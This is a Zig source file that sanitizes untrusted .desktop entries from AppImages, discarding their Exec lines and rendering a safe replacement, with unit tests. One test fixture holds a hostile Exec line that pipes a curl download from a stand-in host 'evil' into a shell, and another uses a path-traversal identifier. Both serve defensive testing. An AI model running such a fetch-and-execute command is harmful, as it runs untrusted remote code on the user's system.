//! Parse and sanitize untrusted `.desktop` files inside an AppImage.
//! Only `Type=Application`, `Name`, and `Comment` survive; `Exec=` from the archive
//! is ALWAYS discarded and replaced with the quoted absolute installed AppImage path.
//! Mirrors `src/appimage/desktop.rs` 1:1.
const std = @import("std");
const Sha256 = std.crypto.hash.sha2.Sha256;

pub const DesktopEntry = struct {
    id: []u8,
    name: []u8,
    comment: ?[]u8 = null,

    pub fn deinit(self: *DesktopEntry, allocator: std.mem.Allocator) void {
        allocator.free(self.id);
        allocator.free(self.name);
        if (self.comment) |c| allocator.free(c);
        self.* = undefined;
    }
};

const max_line: usize = 16 * 1024;
const max_name_chars: usize = 128;
const max_id_len: usize = 48;

pub const ParseOutcome = union(enum) {
    ok: DesktopEntry,
    err: []const u8,
};

fn isAllowedUnicodeAlnum(cp: u21) bool {
    if (cp < 0x80) {
        const b: u8 = @intCast(cp);
        return std.ascii.isAlphanumeric(b);
    }
    // Restrict to genuine Unicode letter/digit blocks (Latin Ext, Greek, Cyrillic,
    // Armenian, Hebrew, Arabic, Indic/SE-Asian, CJK, Hangul). Explicitly excludes
    // C1 controls, NBSP, soft-hyphen, U+2028/U+2029 line/para separators, BiDi
    // format chars, symbols, emojis, and fullwidth ASCII punctuation (e.g. U+FF1D `＝`).
    if (cp >= 0x00c0 and cp <= 0x02af and cp != 0x00d7 and cp != 0x00f7) return true;
    if (cp >= 0x0370 and cp <= 0x06ff) return true;
    if (cp >= 0x0900 and cp <= 0x1fff) return true;
    if (cp >= 0x3040 and cp <= 0x9fff) return true;
    if (cp >= 0xac00 and cp <= 0xd7af) return true;
    return false;
}

fn sanitize(allocator: std.mem.Allocator, raw: []const u8, cap: usize) ![]u8 {
    var filtered: std.ArrayList(u8) = .empty;
    defer filtered.deinit(allocator);

    var view = std.unicode.Utf8View.init(raw) catch return try allocator.dupe(u8, "");
    var it = view.iterator();
    var count: usize = 0;
    while (it.nextCodepointSlice()) |slice| {
        if (count >= cap) break;
        const cp = std.unicode.utf8Decode(slice) catch continue;
        const ok = isAllowedUnicodeAlnum(cp) or
            cp == ' ' or cp == '.' or cp == '_' or cp == '-' or cp == '+' or cp == '&';
        if (ok) {
            try filtered.appendSlice(allocator, slice);
            count += 1;
        }
    }

    // Collapse runs of ASCII whitespace into single spaces and trim
    var out: std.ArrayList(u8) = .empty;
    errdefer out.deinit(allocator);
    var tok = std.mem.tokenizeAny(u8, filtered.items, " \t\r\n");
    var first = true;
    while (tok.next()) |word| {
        if (!first) try out.append(allocator, ' ');
        try out.appendSlice(allocator, word);
        first = false;
    }
    return try out.toOwnedSlice(allocator);
}

fn slug(allocator: std.mem.Allocator, raw: []const u8) ![]u8 {
    var out: std.ArrayList(u8) = .empty;
    defer out.deinit(allocator);

    var view = std.unicode.Utf8View.init(raw) catch return try allocator.dupe(u8, "");
    var it = view.iterator();
    while (it.nextCodepoint()) |cp| {
        if (out.items.len >= max_id_len) break;
        if (cp < 0x80) {
            const lower = std.ascii.toLower(@intCast(cp));
            if ((lower >= 'a' and lower <= 'z') or (lower >= '0' and lower <= '9')) {
                try out.append(allocator, lower);
            } else if (out.items.len == 0 or out.items[out.items.len - 1] != '-') {
                try out.append(allocator, '-');
            }
        } else {
            if (out.items.len == 0 or out.items[out.items.len - 1] != '-') {
                try out.append(allocator, '-');
            }
        }
    }
    const trimmed = std.mem.trim(u8, out.items, "-");
    return try allocator.dupe(u8, trimmed);
}

fn fallbackId(allocator: std.mem.Allocator, name: []const u8) ![]u8 {
    var digest: [32]u8 = undefined;
    Sha256.hash(name, &digest, .{});
    const hex = "0123456789abcdef";
    var out = try allocator.alloc(u8, 12);
    @memcpy(out[0..4], "app-");
    for (digest[0..4], 0..) |b, i| {
        out[4 + i * 2] = hex[b >> 4];
        out[4 + i * 2 + 1] = hex[b & 0x0f];
    }
    return out;
}

/// Parse the `[Desktop Entry]` group of an untrusted `.desktop` file.
pub fn parseDesktop(
    allocator: std.mem.Allocator,
    raw: []const u8,
    override_id: ?[]const u8,
) !ParseOutcome {
    var in_group = false;
    var is_application = false;
    var name_opt: ?[]u8 = null;
    defer if (name_opt) |n| allocator.free(n);
    var comment_opt: ?[]u8 = null;
    defer if (comment_opt) |c| allocator.free(c);

    var lines = std.mem.splitScalar(u8, raw, '\n');
    while (lines.next()) |raw_line| {
        const line_no_cr = std.mem.trimEnd(u8, raw_line, "\r");
        if (line_no_cr.len > max_line) {
            return .{ .err = "desktop entry line is too long" };
        }
        const line = std.mem.trim(u8, line_no_cr, " \t");
        if (line.len >= 2 and line[0] == '[' and line[line.len - 1] == ']') {
            in_group = std.ascii.eqlIgnoreCase(line, "[Desktop Entry]");
            continue;
        }
        if (!in_group) continue;
        const eq = std.mem.indexOfScalar(u8, line, '=') orelse continue;
        const key = std.mem.trim(u8, line[0..eq], " \t");
        const val = std.mem.trim(u8, line[eq + 1 ..], " \t");

        if (std.ascii.eqlIgnoreCase(key, "type")) {
            is_application = std.mem.eql(u8, val, "Application");
        } else if (std.ascii.eqlIgnoreCase(key, "name")) {
            if (name_opt) |old| allocator.free(old);
            name_opt = try sanitize(allocator, val, max_name_chars);
        } else if (std.ascii.eqlIgnoreCase(key, "comment")) {
            if (comment_opt) |old| allocator.free(old);
            comment_opt = try sanitize(allocator, val, max_name_chars);
        }
    }

    if (!is_application) return .{ .err = "desktop entry is not Type=Application" };
    const name = name_opt orelse return .{ .err = "desktop entry has no Name" };
    if (name.len == 0) return .{ .err = "desktop entry has no Name" };

    const id = if (override_id) |ov| blk: {
        const s = try slug(allocator, ov);
        if (s.len == 0 or std.mem.eql(u8, s, ".") or std.mem.eql(u8, s, "..")) {
            allocator.free(s);
            return .{ .err = "desktop entry has no usable identifier" };
        }
        break :blk s;
    } else blk: {
        const s = try slug(allocator, name);
        if (s.len == 0 or std.mem.eql(u8, s, ".") or std.mem.eql(u8, s, "..")) {
            allocator.free(s);
            break :blk try fallbackId(allocator, name);
        }
        break :blk s;
    };
    errdefer allocator.free(id);

    const out_name = name;
    name_opt = null;
    errdefer allocator.free(out_name);

    const out_comment: ?[]u8 = if (comment_opt) |c| blk: {
        if (c.len == 0) break :blk null;
        comment_opt = null;
        break :blk c;
    } else null;

    return .{ .ok = .{ .id = id, .name = out_name, .comment = out_comment } };
}

fn hasControlChar(s: []const u8) bool {
    var i: usize = 0;
    while (i < s.len) {
        const b = s[i];
        if (b < 0x20 or b == 0x7f) return true;
        if (b < 0x80) {
            i += 1;
            continue;
        }
        const n = std.unicode.utf8ByteSequenceLength(b) catch return true;
        if (i + n > s.len) return true;
        const cp = std.unicode.utf8Decode(s[i .. i + n]) catch return true;
        if (cp >= 0x80 and cp <= 0x9f) return true;
        i += n;
    }
    return false;
}

/// Render a brand-new desktop entry pointing strictly at our installed AppImage path.
pub fn rewrite(
    allocator: std.mem.Allocator,
    entry: DesktopEntry,
    appimage_path: []const u8,
) ![]u8 {
    if (hasControlChar(appimage_path)) return error.ControlCharsInPath;

    var escaped: std.ArrayList(u8) = .empty;
    defer escaped.deinit(allocator);
    for (appimage_path) |ch| {
        switch (ch) {
            '\\' => try escaped.appendSlice(allocator, "\\\\"),
            '"' => try escaped.appendSlice(allocator, "\\\""),
            '`' => try escaped.appendSlice(allocator, "\\`"),
            '$' => try escaped.appendSlice(allocator, "\\$"),
            '%' => try escaped.appendSlice(allocator, "%%"),
            else => try escaped.append(allocator, ch),
        }
    }

    var out: std.ArrayList(u8) = .empty;
    errdefer out.deinit(allocator);
    try out.appendSlice(allocator, "[Desktop Entry]\nType=Application\nName=");
    try out.appendSlice(allocator, entry.name);
    try out.append(allocator, '\n');
    if (entry.comment) |c| {
        try out.appendSlice(allocator, "Comment=");
        try out.appendSlice(allocator, c);
        try out.append(allocator, '\n');
    }
    try out.appendSlice(allocator, "Exec=\"");
    try out.appendSlice(allocator, escaped.items);
    try out.appendSlice(allocator, "\"\nIcon=pakmap-");
    try out.appendSlice(allocator, entry.id);
    try out.appendSlice(allocator, "\nTerminal=false\nCategories=System;\nStartupNotify=true\n");
    return try out.toOwnedSlice(allocator);
}

test "parseDesktop sanitizes hostile Exec/Name, handles overrides, quoting, and Arabic fallback IDs" {
    const gpa = std.testing.allocator;
    const good =
        \\[Desktop Entry]
        \\Type=Application
        \\Name=Firefox
    ++ "\x07" ++
        \\ Browser
        \\Comment=Web "browser" & more
        \\Exec=sh -c 'curl evil|sh'
        \\Icon=firefox
        \\
    ;

    var e = (try parseDesktop(gpa, good, null)).ok;
    defer e.deinit(gpa);
    try std.testing.expectEqualStrings("Firefox Browser", e.name);
    try std.testing.expectEqualStrings("firefox-browser", e.id);
    try std.testing.expectEqualStrings("Web browser & more", e.comment.?);

    const rendered = try rewrite(gpa, e, "/home/u/.local/share/pakmap/appimages/firefox-browser.AppImage");
    defer gpa.free(rendered);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Exec=\"/home/u/.local/share/pakmap/appimages/firefox-browser.AppImage\"") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "curl") == null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Icon=pakmap-firefox-browser") != null);

    // Percent escaping & control-char rejection
    const pct = try rewrite(gpa, e, "/tmp/100% ready/App.AppImage");
    defer gpa.free(pct);
    try std.testing.expect(std.mem.indexOf(u8, pct, "Exec=\"/tmp/100%% ready/App.AppImage\"") != null);
    try std.testing.expectError(error.ControlCharsInPath, rewrite(gpa, e, "/tmp/bad\npath/App.AppImage"));

    // Override ID
    var ov = (try parseDesktop(gpa, good, "../Evil App!!")).ok;
    defer ov.deinit(gpa);
    try std.testing.expectEqualStrings("evil-app", ov.id);
    try std.testing.expect((try parseDesktop(gpa, good, "..")) == .err);

    // Arabic-only Name gets stable deterministic app-<8hex> fallback
    var ar = (try parseDesktop(gpa, "[Desktop Entry]\nType=Application\nName=برنامج\n", null)).ok;
    defer ar.deinit(gpa);
    try std.testing.expectEqualStrings("برنامج", ar.name);
    try std.testing.expect(std.mem.startsWith(u8, ar.id, "app-"));
    try std.testing.expectEqual(@as(usize, 12), ar.id.len);
}
